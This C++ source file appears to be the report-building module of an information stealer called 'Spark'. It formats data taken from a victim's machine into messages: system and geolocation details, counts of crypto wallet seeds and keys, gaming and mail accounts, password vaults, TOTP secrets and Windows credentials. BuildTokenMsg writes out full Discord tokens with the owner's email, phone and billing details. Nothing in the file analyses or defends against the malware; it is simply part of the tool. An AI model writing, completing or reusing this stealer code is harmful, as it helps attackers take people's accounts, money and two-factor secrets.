#include "report.h"
#include "sysinfo.h"
#include "geo.h"
#include "clipboard.h"

std::string BuildSpark(const SysData& s, const Geo& g, const CryptoOut& c, const ExodusOut& e, const GamingOut& gm, const WifiOut& w, const VpnOut& v, const MailOut& m, const PassmanOut& p, const TotpOut& t, const CorpOut& co, const FileGrabOut& f) {
    std::string pip = g.query.empty() ? "n/a" : g.query;
    std::string tz = g.tz.empty() ? "n/a" : g.tz;
    std::string geo = "n/a";
    if (!g.query.empty() || !g.city.empty()) {
        std::string city = g.city.empty() ? "?" : g.city;
        std::string reg = g.region.empty() ? "?" : g.region;
        std::string c = g.country.empty() ? "?" : g.country;
        geo = city + ", " + reg + " (" + c + ")";
        if (!g.zip.empty()) geo += " " + g.zip;
    }

    std::string r;
    r += "\xE2\x9A\xA1" "Spark Report" "\xE2\x9A\xA1" "\n\n";
    r += "\xF0\x9F\x91\xA4" " " + s.user + "\n";
    r += "  \xE2\x80\xA2" " Hostname: " + s.host + "\n";
    r += "  \xE2\x80\xA2" " OS: " + s.os + "\n";
    r += "  \xE2\x80\xA2" " CPU: " + s.cpu + "\n";
    r += "  \xE2\x80\xA2" " RAM: " + s.ram + "\n";
    r += "  \xE2\x80\xA2" " Uptime: " + s.uptime + "\n";
    r += "  \xE2\x80\xA2" " Local IP: " + s.lip + "\n\n";
    r += "\xF0\x9F\x8C\x8E" " Network\n";
    r += "  \xE2\x80\xA2" " Public IP: " + pip + "\n";
    r += "  \xE2\x80\xA2" " Geolocation: " + geo + "\n";
    r += "  \xE2\x80\xA2" " TimeZone: " + tz + "\n";
    r += "  \xE2\x80\xA2" " crypto=wallets=" + std::to_string(c.nwallets) +
         " seeds=" + std::to_string(c.nseeds) +
         " keys=" + std::to_string(c.nkeys) +
         " files=" + std::to_string(c.nfiles) + "\n";
    r += std::string("  \xE2\x80\xA2") + " exodus=" +
         (e.unlocked ? "unlocked" : (e.found ? "locked" : "absent")) + "\n";
    r += std::string("  \xE2\x80\xA2") + " gaming=steam=" + std::to_string(gm.nsteam) +
         " epic=" + std::to_string(gm.nepic) + " riot=" + std::to_string(gm.nriot) +
         " mc=" + std::to_string(gm.nmc) + " roblox=" + std::to_string(gm.nroblox) +
         " files=" + std::to_string(gm.nfiles) + "\n";
    r += std::string("  \xE2\x80\xA2") + " wifi=nets=" + std::to_string(w.nnets) +
         " files=" + std::to_string(w.nfiles) + "\n";
    r += std::string("  \xE2\x80\xA2") + " vpn=files=" + std::to_string(v.nfiles) + "\n";
    r += std::string("  \xE2\x80\xA2") + " mail=accounts=" + std::to_string(m.naccounts) +
         " files=" + std::to_string(m.nfiles) + "\n";
    r += std::string("  \xE2\x80\xA2") + " vaults=" + std::to_string((long)p.vaults.size()) +
         " files=" + std::to_string(p.nfiles) + "\n";
    r += std::string("  \xE2\x80\xA2") + " totp=apps=" + std::to_string(t.napps) +
         " secrets=" + std::to_string(t.nsecrets) +
         " files=" + std::to_string(t.nfiles) + "\n";
    r += std::string("  \xE2\x80\xA2") + " corp=credman=" + std::to_string(co.ncreds) +
         " accounts=" + std::to_string(co.naccounts) +
         " files=" + std::to_string(co.nfiles) + "\n";
    r += std::string("  \xE2\x80\xA2") + " files=" + std::to_string(f.nfiles) +
         " bytes=" + std::to_string(f.nbytes / 1024) + "kb";
    return r;
}

std::string BuildClip(const std::string& cb) {
    return "\xF0\x9F\x93\x8B" "Clipboard" "\xF0\x9F\x93\x8B" "\n  \xE2\x80\xA2 Items "
         + std::to_string(ClipItems(cb));
}

std::string BuildTokenMsg(const std::vector<DiscordHit>& hits) {
    std::string r = "\xF0\x9F\x94\x91" "Discord Tokens" "\xF0\x9F\x94\x91" "\n";
    if (hits.empty()) {
        r += "  \xE2\x80\xA2" " No valid token found";
        return r;
    }
    for (size_t i = 0; i < hits.size(); i++) {
        const DiscordHit& h = hits[i];
        if (i > 0) r += "\n";
        r += "  \xE2\x80\xA2" " [" + h.client + "] " + h.username;
        if (!h.id.empty()) r += " (" + h.id + ")\n";
        else r += "\n";
        r += "    Email: " + h.email + " | Phone: " + h.phone + "\n";
        r += "    Nitro: " + h.nitro + " | Badges: " + h.badges + "\n";
        r += "    Billing: " + h.billing + "\n";
        std::string g = h.guilds.empty() ? "None" : h.guilds;
        size_t gp = 0;
        while ((gp = g.find('\n', gp)) != std::string::npos) {
            g.replace(gp, 1, "\n    ");
            gp += 5;
        }
        r += "    HQ Guilds:\n    " + g + "\n";
        r += "    Token: " + h.token;
    }
    return r;
}

std::string BuildBrowserMsg(const BrowserOut& b) {
    return b.summary;
}

std::string BuildTelegramMsg(const TgOut& t) {
    return t.summary;
}

std::string BuildSshMsg(const SshOut& s) {
    return s.summary;
}
